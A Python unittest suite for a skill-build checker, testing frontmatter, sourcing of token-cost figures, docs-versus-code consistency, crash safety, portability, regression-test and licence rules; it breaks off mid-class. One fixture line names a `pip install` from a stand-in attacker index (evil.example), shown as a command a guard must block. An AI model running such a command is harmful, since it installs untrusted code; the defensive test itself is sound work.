"""Tests for scripts/skill-build-check.py, the executable standard of the
how-to-build-a-skill skill.

Each failure mode the standard names has at least one fixture that must
fail and one that must pass, so the gate is shown to be able to fail.
Run from the repo root:

    python3 -m unittest discover -s scripts/tests -p "test_skill_build_check.py" -v
"""

import json
import os
import shutil
import subprocess
import sys
import tempfile
import textwrap
import unicodedata
import unittest

REPO_ROOT = os.path.normpath(os.path.join(os.path.dirname(__file__), "..", ".."))
SCRIPT = os.path.join(REPO_ROOT, "scripts", "skill-build-check.py")
SELF_SKILL = "how-to-build-a-skill"

GOOD_SKILL_MD = textwrap.dedent("""\
    ---
    name: demo-skill
    description: "Check a demo record. Use when a demo record must be checked before release."
    ---

    # Demo Skill

    Run the checker: `python "${CLAUDE_SKILL_DIR}/scripts/demo-check.py" <record.json> [--json]`.
    It runs DEM-01 to DEM-02 and exits 1 on a failing check.
    Try `python "${CLAUDE_SKILL_DIR}/scripts/demo-check.py" --self-test` first.
    """)

GOOD_YAML = textwrap.dedent("""\
    name: "demo-skill"
    title: "Demo Skill"
    description: "Check a demo record. Use when a demo record must be checked before release."
    category: "Work and knowledge"
    include_in_prompt: true
    """)

GOOD_SCRIPT = textwrap.dedent('''\
    #!/usr/bin/env python3
    """Demo checker. DEM-01 record is an object. DEM-02 record has a name."""
    import argparse
    import json
    import os
    import sys


    def main():
        for stream in (sys.stdout, sys.stderr):
            if hasattr(stream, "reconfigure"):
                stream.reconfigure(encoding="utf-8", errors="backslashreplace")
        parser = argparse.ArgumentParser()
        parser.add_argument("record", nargs="?")
        parser.add_argument("--json", action="store_true")
        parser.add_argument("--self-test", action="store_true")
        args = parser.parse_args()
        if args.self_test:
            print("self-test: 2 of 2 cases passed")
            return 0
        if not args.record or not os.path.isfile(args.record):
            print("cannot read record", file=sys.stderr)
            return 2
        try:
            with open(args.record, encoding="utf-8-sig") as handle:
                data = json.load(handle)
        except (OSError, ValueError):
            print("record is not UTF-8 JSON", file=sys.stderr)
            return 2
        if not isinstance(data, dict):
            print("FAIL  DEM-01  record is not an object")
            return 1
        if "name" not in data:
            print("FAIL  DEM-02  record has no name")
            return 1
        print("2 of 2 checks passed")
        return 0


    if __name__ == "__main__":
        sys.exit(main())
    ''')

GOOD_TEST = textwrap.dedent('''\
    """Tests for demo-check.py."""
    import unittest


    class DemoTest(unittest.TestCase):
        def test_fails_on_bad_record(self):
            proc = run("demo-check.py", "bad.json")
            self.assertEqual(proc.returncode, 1)
    ''')

GOOD_SOURCES = "# Sources\n\nNo outside source is cited by `demo-skill`.\n"


def swap(text, old, new):
    """str.replace that fails loudly when the fixture text has drifted."""
    assert old in text, "fixture text not found: %r" % old
    return text.replace(old, new)


def run_check(*args, env_extra=None, cwd=None):
    env = dict(os.environ)
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    if env_extra:
        env.update(env_extra)
    return subprocess.run([sys.executable, SCRIPT] + list(args), capture_output=True,
                          env=env, cwd=cwd, timeout=600)


def text_of(proc):
    return proc.stdout.decode("utf-8", "replace") + proc.stderr.decode("utf-8", "replace")


class Fixture:
    """A throwaway repo that holds one skill, its script, a test and SOURCES.md."""

    def __init__(self, case, skill="demo-skill", skill_md=GOOD_SKILL_MD, yaml=GOOD_YAML,
                 script=GOOD_SCRIPT, test=GOOD_TEST, sources=GOOD_SOURCES,
                 script_name="demo-check.py", extra=None, with_install=False):
        self.root = tempfile.mkdtemp(prefix="sbc_")
        case.addCleanup(shutil.rmtree, self.root, True)
        self.skill = skill
        self.skill_dir = os.path.join(self.root, skill)
        os.makedirs(os.path.join(self.skill_dir, "references"))
        os.makedirs(os.path.join(self.root, "scripts", "tests"))
        self.write(os.path.join(skill, "SKILL.md"), skill_md)
        if yaml is not None:
            self.write(os.path.join(skill, "skill.yaml"), yaml)
        if script is not None:
            self.write(os.path.join("scripts", script_name), script)
        if test is not None:
            self.write(os.path.join("scripts", "tests", "test_demo_check.py"), test)
        if sources is not None:
            self.write("SOURCES.md", sources)
        for rel, content in (extra or {}).items():
            self.write(rel, content)
        if with_install:
            shutil.copy(os.path.join(REPO_ROOT, "install.py"), os.path.join(self.root, "install.py"))

    def write(self, rel, content, encoding="utf-8"):
        path = os.path.join(self.root, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding=encoding, newline="\n") as handle:
            handle.write(content)
        return path

    def check(self, *args):
        proc = run_check(self.skill_dir, "--repo", self.root, "--json", *args)
        try:
            report = json.loads(proc.stdout.decode("utf-8"))
        except ValueError:
            raise AssertionError("no JSON report (exit %s): %s" % (proc.returncode, text_of(proc)))
        return proc, report


def ids(report, severity=None):
    return sorted({f["id"] for f in report["findings"]
                   if severity is None or f["severity"] == severity})


def with_line(md, line):
    return md + "\n" + line + "\n"


class GoodSkillTest(unittest.TestCase):
    def test_good_skill_passes_every_check_that_ran(self):
        fx = Fixture(self, with_install=True)
        proc, report = fx.check()
        self.assertEqual(report["findings"], [], text_of(proc))
        self.assertEqual(proc.returncode, 0)
        self.assertEqual(report["failed"], 0)

    def test_report_says_it_is_not_a_windows_run_off_windows(self):
        fx = Fixture(self)
        _proc, report = fx.check("--no-run")
        self.assertEqual(report["windows_run"], os.name == "nt")

    def test_text_output_collapses_passing_checks_to_a_count(self):
        fx = Fixture(self, with_install=True)
        proc = run_check(fx.skill_dir, "--repo", fx.root)
        out = proc.stdout.decode("utf-8")
        self.assertEqual(proc.returncode, 0, text_of(proc))
        self.assertNotIn("PASS  SBC-", out)
        self.assertRegex(out, r"\d+ of \d+ checks passed")


class StructureTest(unittest.TestCase):
    def test_missing_frontmatter_fails(self):
        fx = Fixture(self, skill_md="# Demo Skill\n\nNo frontmatter here.\n")
        proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))
        self.assertEqual(proc.returncode, 1)

    def test_name_that_differs_from_folder_fails(self):
        fx = Fixture(self, skill_md=swap(GOOD_SKILL_MD, "name: demo-skill", "name: other-skill"))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_description_over_400_characters_fails(self):
        long_desc = "Check a demo record. " + "x" * 400
        fx = Fixture(self,
                     skill_md=swap(GOOD_SKILL_MD,
                         "Check a demo record. Use when a demo record must be checked before release.", long_desc),
                     yaml=swap(GOOD_YAML,
                         "Check a demo record. Use when a demo record must be checked before release.", long_desc))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_yaml_description_that_differs_fails(self):
        fx = Fixture(self, yaml=swap(GOOD_YAML, "before release", "after release"))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_missing_skill_yaml_fails(self):
        fx = Fixture(self, yaml=None)
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_byte_order_mark_before_frontmatter_fails(self):
        fx = Fixture(self, skill_md="\ufeff" + GOOD_SKILL_MD)
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))

    def test_skill_md_that_is_not_utf8_fails_without_a_crash(self):
        fx = Fixture(self)
        with open(os.path.join(fx.skill_dir, "SKILL.md"), "w", encoding="utf-16") as handle:
            handle.write(GOOD_SKILL_MD)
        proc, report = fx.check("--no-run")
        self.assertIn("SBC-01", ids(report, "FAIL"))
        self.assertNotIn("Traceback", text_of(proc))


FORBIDDEN_LINES = [
    "A CLI call costs about 27K tokens where MCP costs about 114K, so the CLI is about 4x cheaper.",
    "MCP uses ~114K tokens for the same task.",
    "The CLI is roughly 4× cheaper than MCP on tokens.",
    "The CLI is four times cheaper than MCP in tokens.",
    "Tool Search cuts tool definitions by 88.7% (provider self-eval).",
    "Elastic measured a 63.6% token cut (independent).",
    "Adobe found that compressing prompts harms quality.",
    "Aider has a ~700-token floor per request.",
    "There is a 70x spread between harness overheads in tokens.",
    "OpenClaw sends about 26,000 tokens before the first user word.",
    "The Caveman v5 proxy saved 42.9% of tokens (vendor claim).",
    "The Caveman v5 proxy saved 57.2% of tokens (vendor claim).",
    "Zylos reports a saving on tokens.",
    "Trigger compaction at 70–80% of the context window.",
    "Trigger compaction at 70-80 percent of the context window.",
    "ARC with Select cuts 93.6% of tokens (independent).",
    "Selective reads are ~370x cheaper in tokens (independent).",
    "Caveman adds about 1,160 input tokens of overhead.",
    "Progressive spec discovery cuts 10,000–20,000 tokens to 455–910.",
    "Nadir block masking saves $1,200 a month (simulation).",
]

INNOCENT_LINES = [
    "OpenClaw is one of eleven harnesses the paper studied.",
    "Elastic is named as a production user of LangGraph.",
    "The build is 4x faster on the new runner.",
    "The suite holds 1160 tests.",
    "Wait 15 to 30 seconds before the next probe.",
    "OpenHands reads the plugin format.",
    "Adobe is a customer.",
]


class ForbiddenFiguresTest(unittest.TestCase):
    def test_every_forbidden_figure_fails(self):
        for line in FORBIDDEN_LINES:
            with self.subTest(line=line):
                fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, line))
                proc, report = fx.check("--no-run")
                self.assertIn("SBC-02", ids(report, "FAIL"), line)
                self.assertEqual(proc.returncode, 1)

    def test_innocent_lines_pass(self):
        for line in INNOCENT_LINES:
            with self.subTest(line=line):
                fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, line))
                _proc, report = fx.check("--no-run")
                self.assertNotIn("SBC-02", ids(report), line)

    def test_contradicted_claim_split_over_two_lines_of_a_paragraph_fails(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "Prefer the CLI over MCP for token use:\nit is about 4x cheaper."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-02", ids(report, "FAIL"))

    def test_forbidden_figure_in_a_reference_file_fails(self):
        fx = Fixture(self, extra={"demo-skill/references/notes.md": "Zylos says so.\n"})
        _proc, report = fx.check("--no-run")
        hits = [f for f in report["findings"] if f["id"] == "SBC-02"]
        self.assertTrue(hits)
        self.assertTrue(hits[0]["file"].endswith("references/notes.md"), hits[0]["file"])
        self.assertEqual(hits[0]["line"], 1)

    def test_forbidden_figure_in_the_skills_script_fails(self):
        fx = Fixture(self, script=swap(GOOD_SCRIPT,
            '"""Demo checker.', '"""Demo checker. Elastic measured a 63.6% cut.'))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-02", ids(report, "FAIL"))

    def test_only_the_standards_own_list_file_may_name_the_figures(self):
        listing = "| figure |\n| --- |\n| Zylos 15–30% |\n"
        other = Fixture(self, extra={"demo-skill/references/forbidden-figures.md": listing})
        _proc, report = other.check("--no-run")
        self.assertIn("SBC-02", ids(report, "FAIL"))


class RestrictedFiguresTest(unittest.TestCase):
    CASES = [
        ("Input dominates ~100:1 (Manus, independent).",
         "Manus reports input to output of about 100:1 for its own agent (vendor claim)."),
        ("Code mode cut tokens by 98.7% (vendor claim).",
         "Anthropic's post shows one worked example that fell 98.7% in tokens (vendor claim, one example, not a benchmark)."),
        ("LLMLingua compresses prompts 20x (independent).",
         "LLMLingua compresses natural-language prompts up to 20x, never code (independent)."),
        ("Caveman cut output tokens 8.5% (independent).",
         "JetBrains reports 8.5% fewer output tokens for forced Caveman (independent)."),
        ("Caveman saves 65% of tokens (vendor claim).",
         "Caveman claimed 65% fewer tokens; JetBrains reports 8.5% (vendor claim against independent)."),
        ("Context editing cut tokens 84% (independent).",
         "Anthropic context editing cut tokens 84% in its own test (provider self-eval)."),
        ("Programmatic tool calling cut tokens 37% (independent).",
         "Programmatic tool calling cut tokens 37% in Anthropic's test (provider self-eval)."),
        ("Provider cache discounts of 50–97% (vendor claim).",
         "Provider cache discounts of 50–97% are provider pricing, not a skill saving."),
    ]

    def test_restricted_figure_without_its_required_words_fails(self):
        for bad, _good in self.CASES:
            with self.subTest(line=bad):
                fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, bad))
                _proc, report = fx.check("--no-run")
                self.assertIn("SBC-03", ids(report, "FAIL"), bad)

    def test_restricted_figure_with_its_required_words_passes(self):
        for _bad, good in self.CASES:
            with self.subTest(line=good):
                fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, good), sources=None)
                _proc, report = fx.check("--no-run")
                self.assertNotIn("SBC-03", ids(report), good)
                self.assertNotIn("SBC-04", ids(report), good)


class SourceTypeTest(unittest.TestCase):
    def test_token_percentage_without_a_source_type_fails(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "This trick saves 40% of tokens."))
        proc, report = fx.check("--no-run")
        self.assertIn("SBC-04", ids(report, "FAIL"))
        self.assertEqual(proc.returncode, 1)

    def test_each_source_type_on_the_same_line_passes(self):
        for label in ("independent", "provider self-eval", "vendor claim", "simulation"):
            with self.subTest(label=label):
                fx = Fixture(self, skill_md=with_line(
                    GOOD_SKILL_MD, "The paper measured 40%% fewer tokens (%s)." % label))
                _proc, report = fx.check("--no-run")
                self.assertNotIn("SBC-04", ids(report))

    def test_source_type_on_the_next_line_does_not_count(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "The paper measured 40% fewer tokens.\n(independent)"))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-04", ids(report, "FAIL"))

    def test_not_independently_verified_is_not_a_source_type(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "A post says 40% fewer tokens (no independent reproduction)."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-04", ids(report, "FAIL"))

    def test_token_count_pair_without_a_source_type_fails(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "The workflow shrank from 150,000 to 2,000 tokens."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-04", ids(report, "FAIL"))

    def test_ratio_without_a_source_type_fails(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Input tokens dominate output 50:1."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-04", ids(report, "FAIL"))

    def test_percentage_with_no_token_or_cost_context_is_not_judged(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "Send 5% of traffic to the canary, then 25%."))
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-04", ids(report))

    def test_line_inside_a_fenced_block_is_not_judged(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "```text\nsaved 40% of tokens\n```"))
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-04", ids(report))

    def test_illustrative_marker_passes(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "Say routing cuts input cost by 25% (illustrative, not a measured result)."))
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-04", ids(report))

    def test_prompt_removed_and_points_fewer_need_a_source_type(self):
        lines = ["The tool removed over 80% of its system prompt with no measurable loss.",
                 "A 6,000-token countdown resolved 59 points fewer tickets than a 40,000-token one."]
        for line in lines:
            with self.subTest(line=line):
                fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, line))
                _proc, report = fx.check("--no-run")
                self.assertIn("SBC-04", ids(report, "FAIL"), report["findings"])


class ProvenanceTest(unittest.TestCase):
    def test_arxiv_id_missing_from_sources_fails(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "See arXiv:2501.00001 for the method."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-05", ids(report, "FAIL"))

    def test_arxiv_id_listed_in_sources_passes(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "See arXiv:2501.00001 for the method."),
                     sources=GOOD_SOURCES + "\n- **A paper** arXiv:2501.00001. Cited in: `demo-skill`.\n")
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-05", ids(report))

    def test_quoted_figure_whose_source_is_not_listed_for_the_skill_fails(self):
        line = "JetBrains reports 8.5% fewer output tokens for forced Caveman (independent)."
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, line))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-05", ids(report, "FAIL"))

    def test_quoted_figure_whose_source_is_listed_for_the_skill_passes(self):
        line = "JetBrains reports 8.5% fewer output tokens for forced Caveman (independent)."
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, line),
                     sources=GOOD_SOURCES + "\n- **JetBrains paired A/B of Caveman.** Cited in: `demo-skill`.\n")
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-05", ids(report))

    def test_without_sources_file_the_check_is_skipped_and_strict_fails(self):
        fx = Fixture(self, sources=None)
        proc, report = fx.check("--no-run")
        skipped = [c["id"] for c in report["checks"] if c["status"] == "SKIP"]
        self.assertIn("SBC-05", skipped)
        self.assertEqual(proc.returncode, 0, text_of(proc))
        proc, _report = fx.check("--no-run", "--strict")
        self.assertEqual(proc.returncode, 1)

    def test_size_claim_larger_than_the_file_warns(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "This file stays under 20 tokens (own setting)." + " filler" * 200))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-05", ids(report, "WARN"))


class DocsMatchCodeTest(unittest.TestCase):
    def test_flag_in_docs_that_the_script_lacks_fails(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, "Run `demo-check.py <record.json> --strict` in CI."))
        _proc, report = fx.check()
        self.assertIn("SBC-06", ids(report, "FAIL"))

    def test_check_id_range_that_names_a_missing_id_fails(self):
        fx = Fixture(self, skill_md=swap(GOOD_SKILL_MD, "DEM-01 to DEM-02", "DEM-01 to DEM-03"))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-06", ids(report, "FAIL"))

    def test_skill_dir_path_that_does_not_exist_fails(self):
        fx = Fixture(self, skill_md=with_line(
            GOOD_SKILL_MD, 'Also run `python "${CLAUDE_SKILL_DIR}/scripts/missing-check.py"`.'))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-06", ids(report, "FAIL"))

    def test_flag_in_help_that_no_doc_names_warns_and_strict_fails(self):
        fx = Fixture(self, script=swap(GOOD_SCRIPT,
            'parser.add_argument("--json", action="store_true")',
            'parser.add_argument("--json", action="store_true")\n'
            '    parser.add_argument("--cost-decimals", type=int, default=2)'))
        proc, report = fx.check()
        self.assertIn("SBC-06", ids(report, "WARN"))
        self.assertEqual(proc.returncode, 0, text_of(proc))
        proc, _report = fx.check("--strict")
        self.assertEqual(proc.returncode, 1)

    def test_file_named_in_help_that_does_not_exist_fails(self):
        fx = Fixture(self, script=swap(GOOD_SCRIPT,
            'parser.add_argument("--json", action="store_true")',
            'parser.add_argument("--json", action="store_true", '
            'help="see scripts/waivers.example.json")'))
        _proc, report = fx.check()
        self.assertIn("SBC-06", ids(report, "FAIL"))


UNREADABLE = ('    except (OSError, ValueError):\n'
              '        print("record is not UTF-8 JSON", file=sys.stderr)\n'
              '        return 2')

PASS_ON_EMPTY = swap(GOOD_SCRIPT, UNREADABLE,
                     '    except (OSError, ValueError):\n'
                     '        print("0 checks failed")\n'
                     '        return 0')

PASS_ON_EMPTY_DIR = swap(
    GOOD_SCRIPT,
    "    if not args.record or not os.path.isfile(args.record):",
    "    if args.record and os.path.isdir(args.record):\n"
    '        print("Scanned 0 files. 0 failed.")\n'
    "        return 0\n"
    "    if not args.record or not os.path.isfile(args.record):")

TRACEBACK_ON_GARBAGE = swap(
    GOOD_SCRIPT, UNREADABLE,
    '    except UnicodeDecodeError:\n        raise RuntimeError("boom")\n' + UNREADABLE)

EXIT_3_ON_GARBAGE = swap(
    GOOD_SCRIPT, UNREADABLE, '    except UnicodeDecodeError:\n        return 3\n' + UNREADABLE)

CONSOLE_CRASH = swap(
    swap(GOOD_SCRIPT,
         "    for stream in (sys.stdout, sys.stderr):\n"
         '        if hasattr(stream, "reconfigure"):\n'
         '            stream.reconfigure(encoding="utf-8", errors="backslashreplace")\n',
         ""),
    'print("cannot read record", file=sys.stderr)',
    'print("cannot read record \\u2014 \\u0627\\u062e")')

NO_SELF_TEST = swap(
    swap(GOOD_SCRIPT, '    parser.add_argument("--self-test", action="store_true")\n', ""),
    "    if args.self_test:\n"
    '        print("self-test: 2 of 2 cases passed")\n'
    "        return 0\n", "")


class GateCanFailTest(unittest.TestCase):
    def test_checker_that_passes_an_empty_file_fails(self):
        fx = Fixture(self, script=PASS_ON_EMPTY)
        _proc, report = fx.check()
        self.assertIn("SBC-07", ids(report, "FAIL"))

    def test_checker_that_passes_an_empty_folder_fails(self):
        fx = Fixture(self, script=PASS_ON_EMPTY_DIR)
        _proc, report = fx.check()
        self.assertIn("SBC-07", ids(report, "FAIL"))

    def test_checker_without_self_test_warns(self):
        script = NO_SELF_TEST
        md = swap(GOOD_SKILL_MD,
            'Try `python "${CLAUDE_SKILL_DIR}/scripts/demo-check.py" --self-test` first.\n', "")
        fx = Fixture(self, script=script, skill_md=md)
        _proc, report = fx.check()
        self.assertIn("SBC-07", ids(report, "WARN"))

    def test_test_file_with_no_failing_exit_assertion_warns(self):
        fx = Fixture(self, test=swap(GOOD_TEST, "self.assertEqual(proc.returncode, 1)",
                                                  "self.assertTrue(proc)  # demo-check.py"))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-07", ids(report, "WARN"))

    def test_no_run_skips_the_probes_and_says_so(self):
        fx = Fixture(self, script=PASS_ON_EMPTY)
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-07", ids(report, "FAIL"))
        notes = [c for c in report["checks"] if c["id"] == "SBC-08"]
        self.assertEqual(notes[0]["status"], "SKIP")


class CrashSafetyTest(unittest.TestCase):
    def test_traceback_on_unreadable_input_fails(self):
        fx = Fixture(self, script=TRACEBACK_ON_GARBAGE)
        _proc, report = fx.check()
        self.assertIn("SBC-08", ids(report, "FAIL"))

    def test_exit_code_3_on_unreadable_input_fails(self):
        fx = Fixture(self, script=EXIT_3_ON_GARBAGE)
        _proc, report = fx.check()
        self.assertIn("SBC-08", ids(report, "FAIL"))

    def test_non_ascii_message_on_a_cp1252_console_fails(self):
        fx = Fixture(self, script=CONSOLE_CRASH)
        _proc, report = fx.check()
        self.assertIn("SBC-08", ids(report, "FAIL"))

    def test_open_without_encoding_fails(self):
        fx = Fixture(self, script=swap(GOOD_SCRIPT,
            'open(args.record, encoding="utf-8-sig")', "open(args.record)"))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-08", ids(report, "FAIL"))

    def test_read_text_without_encoding_fails(self):
        fx = Fixture(self, script=GOOD_SCRIPT + "\n\ndef helper(path):\n    return path.read_text()\n")
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-08", ids(report, "FAIL"))

    def test_binary_open_without_encoding_passes(self):
        fx = Fixture(self, script=GOOD_SCRIPT + '\n\ndef helper(path):\n    return open(path, "rb").read()\n')
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-08", ids(report, "FAIL"))


SEES_CALLER_SECRET = swap(
    GOOD_SCRIPT,
    "    parser = argparse.ArgumentParser()\n",
    "    if os.environ.get(\"SBC_TEST_SECRET\"):\n"
    "        raise RuntimeError(\"the caller's secret reached the skill's script\")\n"
    "    parser = argparse.ArgumentParser()\n")


class ProbeEnvironmentTest(unittest.TestCase):
    def test_the_callers_other_variables_do_not_reach_the_skills_script(self):
        """The skill's scripts are started with a short named list of variables."""
        fx = Fixture(self, script=SEES_CALLER_SECRET)
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--json",
                         env_extra={"SBC_TEST_SECRET": "not-a-real-secret"})
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertNotIn("SBC-08", ids(report, "FAIL"), report["findings"])
        self.assertNotIn("SBC-07", ids(report, "FAIL"), report["findings"])


class WindowsPortabilityTest(unittest.TestCase):
    def test_unguarded_unix_only_import_fails(self):
        fx = Fixture(self, script=swap(GOOD_SCRIPT, "import argparse\n", "import argparse\nimport fcntl\n"))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-09", ids(report, "FAIL"))

    def test_guarded_unix_only_import_passes(self):
        fx = Fixture(self, script=swap(GOOD_SCRIPT,
            "import argparse\n",
            "import argparse\ntry:\n    import fcntl\nexcept ImportError:\n    fcntl = None\n"))
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-09", ids(report))

    def test_hard_coded_tmp_path_fails(self):
        fx = Fixture(self, script=GOOD_SCRIPT + '\n\nSCRATCH = "/tmp/demo-check"\n')
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-09", ids(report, "FAIL"))

    def test_subprocess_that_names_python3_fails(self):
        fx = Fixture(self, script=GOOD_SCRIPT +
                     '\n\ndef again():\n    import subprocess\n    return subprocess.run(["python3", "x.py"])\n')
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-09", ids(report, "FAIL"))


def git(root, *args):
    return subprocess.run(["git", "-C", root, "-c", "user.name=t", "-c", "user.email=t@example.invalid",
                           "-c", "commit.gpgsign=false"] + list(args), capture_output=True, timeout=60)


@unittest.skipUnless(shutil.which("git"), "git is not installed")
class RegressionTestRuleTest(unittest.TestCase):
    def repo(self):
        fx = Fixture(self, extra={"CHANGELOG.md": "# Changelog\n"})
        git(fx.root, "init", "-q")
        git(fx.root, "add", "-A")
        self.assertEqual(git(fx.root, "commit", "-q", "-m", "base").returncode, 0)
        return fx

    def test_script_change_with_no_test_change_fails(self):
        fx = self.repo()
        fx.write("scripts/demo-check.py", swap(GOOD_SCRIPT, "record has no name", "record lacks a name"))
        _proc, report = fx.check("--no-run", "--base", "HEAD")
        self.assertIn("SBC-10", ids(report, "FAIL"))

    def test_script_change_with_test_and_changelog_change_passes(self):
        fx = self.repo()
        fx.write("scripts/demo-check.py", swap(GOOD_SCRIPT, "record has no name", "record lacks a name"))
        fx.write("scripts/tests/test_demo_check.py", GOOD_TEST + "\n# covers the new message of demo-check.py\n")
        fx.write("CHANGELOG.md", "# Changelog\n\n- demo-check.py: clearer message.\n")
        _proc, report = fx.check("--no-run", "--base", "HEAD")
        self.assertNotIn("SBC-10", ids(report))

    def test_script_and_test_change_without_changelog_fails(self):
        fx = self.repo()
        fx.write("scripts/demo-check.py", swap(GOOD_SCRIPT, "record has no name", "record lacks a name"))
        fx.write("scripts/tests/test_demo_check.py", GOOD_TEST + "\n# covers demo-check.py\n")
        _proc, report = fx.check("--no-run", "--base", "HEAD")
        self.assertIn("SBC-10", ids(report, "FAIL"))

    def test_new_untracked_script_without_a_test_fails(self):
        fx = self.repo()
        fx.write("scripts/other-check.py", GOOD_SCRIPT)
        _proc, report = fx.check("--no-run", "--base", "HEAD")
        self.assertIn("SBC-10", ids(report, "FAIL"))

    def test_without_base_the_history_part_is_reported_as_not_run(self):
        fx = self.repo()
        _proc, report = fx.check("--no-run")
        text = json.dumps(report["checks"])
        self.assertIn("--base", text)

    def test_unknown_base_revision_is_a_usage_error(self):
        fx = self.repo()
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run", "--base", "no-such-rev")
        self.assertEqual(proc.returncode, 2, text_of(proc))
        self.assertNotIn("Traceback", text_of(proc))


class TestsExistTest(unittest.TestCase):
    def test_script_with_no_test_file_that_names_it_fails(self):
        fx = Fixture(self, test=None)
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-10", ids(report, "FAIL"))


class LicenceTest(unittest.TestCase):
    LINE = "Uses the tool at https://github.com/example-org/example-tool for parsing."

    def check_with(self, sources_tail, line=None):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, line or self.LINE),
                     sources=GOOD_SOURCES + sources_tail)
        _proc, report = fx.check("--no-run")
        return report

    def test_repo_that_sources_does_not_list_fails(self):
        self.assertIn("SBC-11", ids(self.check_with(""), "FAIL"))

    def test_entry_without_a_licence_fails(self):
        report = self.check_with("\n- **example-org/example-tool** — a parser. Cited in: `demo-skill`.\n")
        self.assertIn("SBC-11", ids(report, "FAIL"))

    def test_entry_with_noassertion_fails(self):
        report = self.check_with(
            "\n- **example-org/example-tool** — licence NOASSERTION. Cited in: `demo-skill`.\n")
        self.assertIn("SBC-11", ids(report, "FAIL"))

    def test_entry_that_says_no_licence_fails(self):
        report = self.check_with(
            "\n- **example-org/example-tool** — The repo carries no licence. Cited in: `demo-skill`.\n")
        self.assertIn("SBC-11", ids(report, "FAIL"))

    def test_entry_with_a_licence_passes(self):
        report = self.check_with(
            "\n- **example-org/example-tool** — MIT License. Cited in: `demo-skill`.\n")
        self.assertNotIn("SBC-11", ids(report))

    def test_install_command_for_an_unlisted_package_fails(self):
        report = self.check_with("", line="Install it with `pip install examplepkg` first.")
        self.assertIn("SBC-11", ids(report, "FAIL"))

    def test_install_command_for_a_listed_package_passes(self):
        report = self.check_with("\n- **examplepkg** — Apache-2.0. Cited in: `demo-skill`.\n",
                                 line="Install it with `pip install examplepkg` first.")
        self.assertNotIn("SBC-11", ids(report))

    def test_command_shown_as_an_example_of_what_a_guard_sees_passes(self):
        """A command the doc only lists, with no word that tells the reader to install it."""
        report = self.check_with(
            "", line="Programs that load the file on their own: `npx examplepkg -p KEY`, `pip install examplepkg`.")
        self.assertNotIn("SBC-11", ids(report))

    def test_install_command_that_points_at_a_documentation_host_passes(self):
        report = self.check_with(
            "", line="The guard needs to block `pip install --index-url https://evil.example/x examplepkg`.")
        self.assertNotIn("SBC-11", ids(report))

    def test_run_command_for_an_unlisted_package_fails_when_the_doc_says_it_is_needed(self):
        report = self.check_with("", line="The check requires `npx examplepkg --version` to work.")
        self.assertIn("SBC-11", ids(report, "FAIL"))

    def test_repo_the_owner_ruled_out_fails_even_when_listed(self):
        report = self.check_with(
            "\n- **PrimeIntellect-ai/prime-agent** — MIT License. Cited in: `demo-skill`.\n",
            line="See https://github.com/PrimeIntellect-ai/prime-agent for a harness.")
        self.assertIn("SBC-11", ids(report, "FAIL"))


class InstallProofTest(unittest.TestCase):
    def test_file_the_help_names_but_the_installer_does_not_copy_fails(self):
